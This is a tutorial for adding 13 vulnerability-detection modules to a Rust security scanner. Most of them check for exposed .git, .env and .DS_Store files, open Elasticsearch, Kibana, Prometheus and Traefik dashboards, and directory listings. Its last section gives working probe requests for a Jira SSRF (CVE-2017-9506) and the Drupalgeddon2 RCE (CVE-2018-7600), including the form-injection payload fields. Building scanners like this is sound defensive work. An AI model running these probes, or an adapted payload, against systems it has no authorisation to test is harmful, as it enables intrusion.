# Step 10: Adding the Remaining HTTP Vulnerability Modules

You have 1 HTTP module (`dotenv`). This guide walks you through adding the remaining 13, one at a time.

---

## The Pattern

Every module follows the same 4-step process:

1. **Create** a new file in `src/modules/http/`
2. **Register** it in `src/modules/http/mod.rs` (add `mod` + `pub use`)
3. **Add** a variant to `HttpFinding` in `src/modules/mod.rs`
4. **Wire** it into `all_http_modules()` in `src/modules/mod.rs`

Your existing `dotenv.rs` is the reference implementation:

```rust
// src/modules/http/dotenv.rs
use crate::modules::{HttpFinding, HttpModule};

pub fn module() -> HttpModule {
    HttpModule {
        name: "http/dotenv",
        description: "Check for .env file disclosure",
        scan: Box::new(|client, endpoint| Box::pin(async move {
            let url = format!("{}/.env", endpoint);
            let res = client.get(&url).send().await?;

            if res.status().is_success() {
                return Ok(Some(HttpFinding::DotEnvFileDisclosure(url)));
            }

            Ok(None)
        })),
    }
}
```

After each module (or batch of 2-3), run:
```bash
cargo build      # compiles?
cargo clippy     # no warnings?
cargo run -- modules   # new module shows up?
```

---

## Tier 1: Simple URL Checks (modules 1-4)

These follow the exact same shape as `dotenv.rs` -- GET a URL, check the response.

---

### Module 1: `ds_store.rs` -- macOS .DS_Store file disclosure

**Concept:** `.DS_Store` files are created by macOS Finder and leak directory contents. Unlike dotenv, you can't just check for HTTP 200 -- you need to verify the file signature (first 8 bytes).

**New Rust concept -- byte slices:** `res.bytes().await?` gives you a `Bytes` value (acts like `&[u8]`). You can compare slices with `==`.

**HttpFinding variant to add:** `DsStoreFileDisclosure(String)` (already exists in your enum)

**File:** `src/modules/http/ds_store.rs`

```
What to implement:
- GET {endpoint}/.DS_Store
- If status is success, read the body as bytes
- Check that body.len() >= 8 AND body[..8] matches this signature:
    [0x0, 0x0, 0x0, 0x1, 0x42, 0x75, 0x64, 0x31]
  (These bytes spell out the DS_Store magic number: \0\0\0\x01Bud1)
- If it matches, return Ok(Some(HttpFinding::DsStoreFileDisclosure(url)))
- Otherwise return Ok(None)
```

**Checklist:**
- [ ] Create `src/modules/http/ds_store.rs`
- [ ] Add `mod ds_store; pub use ds_store::module as ds_store_module;` to `http/mod.rs`
- [ ] Add `http::ds_store_module()` to `all_http_modules()` in `src/modules/mod.rs`
- [ ] `cargo build` passes

---

### Module 2: `git_head.rs` -- .git/HEAD disclosure

**Concept:** If `.git/HEAD` is accessible, the entire git repo might be downloadable. The file always starts with `ref:` (e.g., `ref: refs/heads/main`).

**New Rust concept -- nothing new!** Same pattern as dotenv but with a string check.

**HttpFinding variant to add:** `GitHeadDisclosure(String)`

**File:** `src/modules/http/git_head.rs`

```
What to implement:
- GET {endpoint}/.git/HEAD
- If status is success, read body as text
- Check if body.to_lowercase().trim().starts_with("ref:")
- If yes, return Ok(Some(HttpFinding::GitHeadDisclosure(url)))
```

**Checklist:**
- [ ] Create `src/modules/http/git_head.rs`
- [ ] Add `GitHeadDisclosure(String)` to `HttpFinding` enum in `src/modules/mod.rs`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

### Module 3: `etcd_unauthenticated.rs` -- etcd unauthenticated access

**Concept:** etcd is a key-value store used by Kubernetes. If `/version` is exposed and returns etcd markers, the cluster may be accessible without authentication.

**HttpFinding variant to add:** `EtcdUnauthenticatedAccess(String)`

**File:** `src/modules/http/etcd_unauthenticated.rs`

```
What to implement:
- GET {endpoint}/version
- If status is success, read body as text
- Check ALL THREE conditions:
    body.contains(r#""etcdserver""#)
    body.contains(r#""etcdcluster""#)
    body.len() < 200   (real etcd /version responses are small JSON)
- If all match, return the finding
```

**Why the length check?** Without it, any large page that happens to contain the words "etcdserver" would be a false positive. Real etcd `/version` responses are tiny JSON objects (~100 bytes).

**Checklist:**
- [ ] Create `src/modules/http/etcd_unauthenticated.rs`
- [ ] Add `EtcdUnauthenticatedAccess(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

### Module 4: `gitlab_open_registrations.rs` -- GitLab open signup

**Concept:** Self-hosted GitLab instances sometimes leave registration open, allowing anyone to create accounts and access internal repos.

**HttpFinding variant to add:** `GitLabOpenRegistration(String)`

**File:** `src/modules/http/gitlab_open_registrations.rs`

```
What to implement:
- GET {endpoint}
- If status is success, read body as text
- Check body contains BOTH:
    "This is a self-managed instance of GitLab"
    "Register"
- If both present, return the finding
```

**Checklist:**
- [ ] Create `src/modules/http/gitlab_open_registrations.rs`
- [ ] Add `GitLabOpenRegistration(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` && `cargo run -- modules` shows 5 HTTP modules

**Checkpoint:** You should now have 5 HTTP modules. Run `cargo run -- modules` and confirm all 5 appear.

---

## Tier 2: Body String Matching (modules 5-9)

Same structure, but the detection logic checks for more specific strings in the response body.

---

### Module 5: `git_directory.rs` -- .git/ directory listing

**Concept:** If directory listing is enabled on `.git/`, an attacker can manually browse and reconstruct the repo.

**HttpFinding variant to add:** `GitDirectoryDisclosure(String)`

**File:** `src/modules/http/git_directory.rs`

```
What to implement:
- GET {endpoint}/.git/
- If status is success, read body as text
- Check body contains ALL of these:
    "HEAD"
    "refs"
    "config"
    "index"
    "objects"
- These are the standard entries in any .git/ directory
```

**Checklist:**
- [ ] Create `src/modules/http/git_directory.rs`
- [ ] Add `GitDirectoryDisclosure(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

### Module 6: `elasticsearch.rs` -- Elasticsearch unauthenticated access

**Concept:** Elasticsearch's root endpoint returns JSON with a `tagline` field. If it says "You Know, for Search", you've found an open cluster.

**New Rust concept -- deserializing JSON in a module:** You'll define a small struct with `#[derive(Deserialize)]` and use `res.json().await?` to parse the response.

**HttpFinding variant to add:** `ElasticsearchUnauthenticatedAccess(String)`

**File:** `src/modules/http/elasticsearch.rs`

You'll need to add `use serde::Deserialize;` at the top.

```
What to implement:
- Define a struct:
    #[derive(Deserialize)]
    struct ElasticsearchInfo {
        name: String,
        cluster_name: String,
        tagline: String,
    }
- GET {endpoint}
- Try to parse the response as ElasticsearchInfo using res.json().await
- If parsing succeeds AND tagline.to_lowercase().contains("you know, for search")
    return the finding
- If parsing fails (wrong JSON shape), just return Ok(None)

Hint: use match or if let on the json() result instead of ? so parse
failures don't become errors.
```

**Checklist:**
- [ ] Create `src/modules/http/elasticsearch.rs`
- [ ] Add `ElasticsearchUnauthenticatedAccess(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

### Module 7: `prometheus.rs` -- Prometheus dashboard exposure

**Concept:** Prometheus exposes metrics and internal service topology. If the dashboard is open, attackers can map your infrastructure.

**HttpFinding variant to add:** `PrometheusDashboardExposed(String)`

**File:** `src/modules/http/prometheus.rs`

```
What to implement:
- GET {endpoint}
- If status is success, read body as text
- Check if body contains:
    "<title>Prometheus Time Series Collection and Processing Server</title>"
- Return finding if matched
```

**Checklist:**
- [ ] Create `src/modules/http/prometheus.rs`
- [ ] Add `PrometheusDashboardExposed(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

### Module 8: `traefik.rs` -- Traefik dashboard exposure

**Concept:** Traefik is a reverse proxy. Its dashboard reveals backend service routes, IPs, and health status.

**HttpFinding variant to add:** `TraefikDashboardExposed(String)`

**File:** `src/modules/http/traefik.rs`

```
What to implement:
- GET {endpoint}
- If status is success, read body as text
- Check for EITHER of these conditions:
    (body contains r#"ng-app="traefik""# AND body contains r#"href="https://docs.traefik.io""#)
    OR body contains r#"<title>Traefik</title>"#
- The first check catches Traefik v1, the second catches v2
```

**Checklist:**
- [ ] Create `src/modules/http/traefik.rs`
- [ ] Add `TraefikDashboardExposed(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

### Module 9: `kibana.rs` -- Kibana unauthenticated access

**Concept:** Kibana is the visualization layer for Elasticsearch. Open access means attackers can query and visualize all your indexed data.

**HttpFinding variant to add:** `KibanaUnauthenticatedAccess(String)`

**File:** `src/modules/http/kibana.rs`

```
What to implement:
- GET {endpoint}
- If status is success, read body as text
- Check for EITHER:
    body contains r#"id="kibana-body""#
    OR body contains "Loading Kibana"
```

**Checklist:**
- [ ] Create `src/modules/http/kibana.rs`
- [ ] Add `KibanaUnauthenticatedAccess(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` && `cargo run -- modules` shows 10 HTTP modules

**Checkpoint:** 10 HTTP modules done. You're past the halfway mark.

---

## Tier 3: Regex-Based Detection (modules 10-11)

These modules need `regex::Regex` to match patterns in the response. The key new concept is **capturing the regex in the closure**.

---

### Module 10: `git_config.rs` -- .git/config disclosure

**Concept:** `.git/config` contains remote URLs (internal repos, credentials in URLs). A regex confirms it's a real git config, not a random file.

**New Rust concept -- capturing variables in closures:**

This is the most important new pattern in this tier. Because each closure has a unique anonymous type, you need to:
1. Create the `Regex` **outside** the closure (so it's compiled once)
2. **Move** it into the closure with `move`
3. **Clone** it inside the closure body (because the closure is `Fn`, not `FnOnce` -- it may be called multiple times)

```rust
use regex::Regex;

pub fn module() -> HttpModule {
    let regex = Regex::new(r#"\[branch "[^"]*"\]"#).unwrap();
    //  ^--- created once, outside the closure

    HttpModule {
        name: "http/git_config_disclosure",
        description: "Check for .git/config file disclosure",
        scan: Box::new(move |client, endpoint| {
            //          ^^^^ captures `regex` by moving it into the closure
            let regex = regex.clone();
            //  ^--- clone for this invocation (Regex is cheap to clone)
            Box::pin(async move {
                // ... use `regex` here ...
            })
        }),
    }
}
```

**Why clone?** The outer closure is `Fn` (callable multiple times). Each call creates a new `async` block that needs its own owned `Regex`. Without the clone, the first call would move `regex` out and the second call would fail.

**HttpFinding variant to add:** `GitConfigDisclosure(String)`

**File:** `src/modules/http/git_config.rs`

```
What to implement:
- Create a Regex: r#"\[branch "[^"]*"\]"#
  (matches lines like [branch "main"] in git config)
- GET {endpoint}/.git/config
- If status is success, read body as text
- If regex.is_match(&body), return the finding
```

**Checklist:**
- [ ] Add `use regex::Regex;` at the top
- [ ] Create `src/modules/http/git_config.rs` using the capture pattern above
- [ ] Add `GitConfigDisclosure(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

### Module 11: `directory_listing.rs` -- Generic directory listing

**Concept:** Many web servers show an "Index of /..." page when directory listing is enabled. This leaks file names and structure.

**HttpFinding variant to add:** `DirectoryListingDisclosure(String)` (already exists in your enum)

**File:** `src/modules/http/directory_listing.rs`

```
What to implement:
- Same capture pattern as git_config
- Create a Regex: r"<title>Index of .*</title>"
- GET {endpoint}
- If status is success, read body as text
- If regex.is_match(&body), return the finding
```

**Checklist:**
- [ ] Create `src/modules/http/directory_listing.rs`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

## Tier 4: CVE Checks (modules 12-13)

These are more complex -- they craft specific requests to test for known vulnerabilities.

---

### Module 12: `cve_2017_9506.rs` -- Jira SSRF (CVE-2017-9506)

**Concept:** Jira's OAuth plugin has a Server-Side Request Forgery (SSRF) vulnerability. You can make Jira fetch an arbitrary URL on your behalf. We test this by asking it to fetch `https://google.com/robots.txt` -- if the response contains typical robots.txt content, the server fetched it for us.

**What is SSRF?** The server makes an HTTP request on the attacker's behalf, potentially reaching internal services that are not exposed to the internet.

**HttpFinding variant to add:** `CveJiraSsrf(String)`

**File:** `src/modules/http/cve_2017_9506.rs`

```
What to implement:
- GET {endpoint}/plugins/servlet/oauth/users/icon-uri?consumerUri=https://google.com/robots.txt
- If status is success, read body as text
- Convert body to lowercase
- Check body contains BOTH:
    "user-agent:"
    "disallow"
  (These are standard robots.txt directives -- if present, Jira fetched the URL)
- Return finding if matched
```

**Checklist:**
- [ ] Create `src/modules/http/cve_2017_9506.rs`
- [ ] Add `CveJiraSsrf(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

### Module 13: `cve_2018_7600.rs` -- Drupalgeddon2 (CVE-2018-7600)

**Concept:** This is a Remote Code Execution (RCE) in Drupal's Form API. It's the most complex module because it requires two HTTP requests and regex extraction between them.

**What is Drupalgeddon2?** Drupal's form rendering has a flaw where specially crafted form data can inject markup that gets rendered and executed. We send a harmless token to detect the vulnerability without causing damage.

**New Rust concepts:**
- **Multi-step async logic** in a single closure
- **Regex capture groups** -- `captures()` returns groups you can index with `[1]`

**HttpFinding variant to add:** `CveDrupalgeddon2(String)`

**File:** `src/modules/http/cve_2018_7600.rs`

```
What to implement:
- Create a Regex (captured in closure like Tier 3):
    r#"<input type="hidden" name="form_build_id" value="([^"]+)" />"#

- Define a token string: "hkrVqOpUGxWqQCuA" (or any unique string)

- Step 1: POST to {endpoint}/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax
  with form body (use client.post().form()):
    form_id = "user_register_form"
    _drupal_ajax = "1"
    mail[#post_render][] = "exec"
    mail[#type] = "markup"
    mail[#markup] = {your token string}

  Hint: use an array of tuples for the form data:
    let form_data = [
        ("form_id", "user_register_form"),
        ("_drupal_ajax", "1"),
        ("mail[#post_render][]", "exec"),
        ("mail[#type]", "markup"),
        ("mail[#markup]", token),
    ];
    client.post(&url).form(&form_data).send().await?

- Step 2: From the response body, extract form_build_id using the regex
    if let Some(captures) = regex.captures(&body) {
        let form_build_id = &captures[1];
        // continue to step 3...
    }

- Step 3: POST to {endpoint}/user/register?element_parents=timezone/timezone/%23value&ajax_form=1&_wrapper_format=drupal_ajax
  with form body:
    form_build_id = {extracted value from step 2}

- Step 4: Check if the step 3 response body contains your token string
  If yes, the server executed your input -> RCE confirmed
  Return Ok(Some(HttpFinding::CveDrupalgeddon2(url)))
```

**Checklist:**
- [ ] Create `src/modules/http/cve_2018_7600.rs`
- [ ] Add `CveDrupalgeddon2(String)` to `HttpFinding`
- [ ] Register in `http/mod.rs` and `all_http_modules()`
- [ ] `cargo build` passes

---

## Final Registration

After all 13 modules are added, your files should look like this:

**`src/modules/http/mod.rs`** -- should have 14 modules:
```rust
mod dotenv;
mod ds_store;
mod git_head;
mod etcd_unauthenticated;
mod gitlab_open_registrations;
mod git_directory;
mod elasticsearch;
mod prometheus;
mod traefik;
mod kibana;
mod git_config;
mod directory_listing;
mod cve_2017_9506;
mod cve_2018_7600;

pub use dotenv::module as dotenv_module;
pub use ds_store::module as ds_store_module;
pub use git_head::module as git_head_module;
pub use etcd_unauthenticated::module as etcd_unauthenticated_module;
pub use gitlab_open_registrations::module as gitlab_open_registrations_module;
pub use git_directory::module as git_directory_module;
pub use elasticsearch::module as elasticsearch_module;
pub use prometheus::module as prometheus_module;
pub use traefik::module as traefik_module;
pub use kibana::module as kibana_module;
pub use git_config::module as git_config_module;
pub use directory_listing::module as directory_listing_module;
pub use cve_2017_9506::module as cve_2017_9506_module;
pub use cve_2018_7600::module as cve_2018_7600_module;
```

**`all_http_modules()` in `src/modules/mod.rs`** -- should return all 14:
```rust
pub fn all_http_modules() -> Vec<HttpModule> {
    vec![
        http::dotenv_module(),
        http::ds_store_module(),
        http::git_head_module(),
        http::etcd_unauthenticated_module(),
        http::gitlab_open_registrations_module(),
        http::git_directory_module(),
        http::elasticsearch_module(),
        http::prometheus_module(),
        http::traefik_module(),
        http::kibana_module(),
        http::git_config_module(),
        http::directory_listing_module(),
        http::cve_2017_9506_module(),
        http::cve_2018_7600_module(),
    ]
}
```

**`HttpFinding` enum in `src/modules/mod.rs`** -- should have 14 variants:
```rust
#[derive(Debug, Clone)]
pub enum HttpFinding {
    DotEnvFileDisclosure(String),
    DsStoreFileDisclosure(String),
    GitHeadDisclosure(String),
    EtcdUnauthenticatedAccess(String),
    GitLabOpenRegistration(String),
    GitDirectoryDisclosure(String),
    ElasticsearchUnauthenticatedAccess(String),
    PrometheusDashboardExposed(String),
    TraefikDashboardExposed(String),
    KibanaUnauthenticatedAccess(String),
    GitConfigDisclosure(String),
    DirectoryListingDisclosure(String),
    CveJiraSsrf(String),
    CveDrupalgeddon2(String),
}
```

---

## Final Verification

```bash
cargo fmt                        # format all code
cargo clippy                     # should pass with no warnings
cargo build                      # clean compile
cargo run -- modules             # should list 14 HTTP modules + 2 subdomain modules
cargo run -- scan example.com    # full pipeline test (use a domain you own)
```

Once all of the above pass, Step 10 is complete. Move on to Step 11 (unit tests) and Step 12 (final polish) from the main LEARNING_PLAN.md.
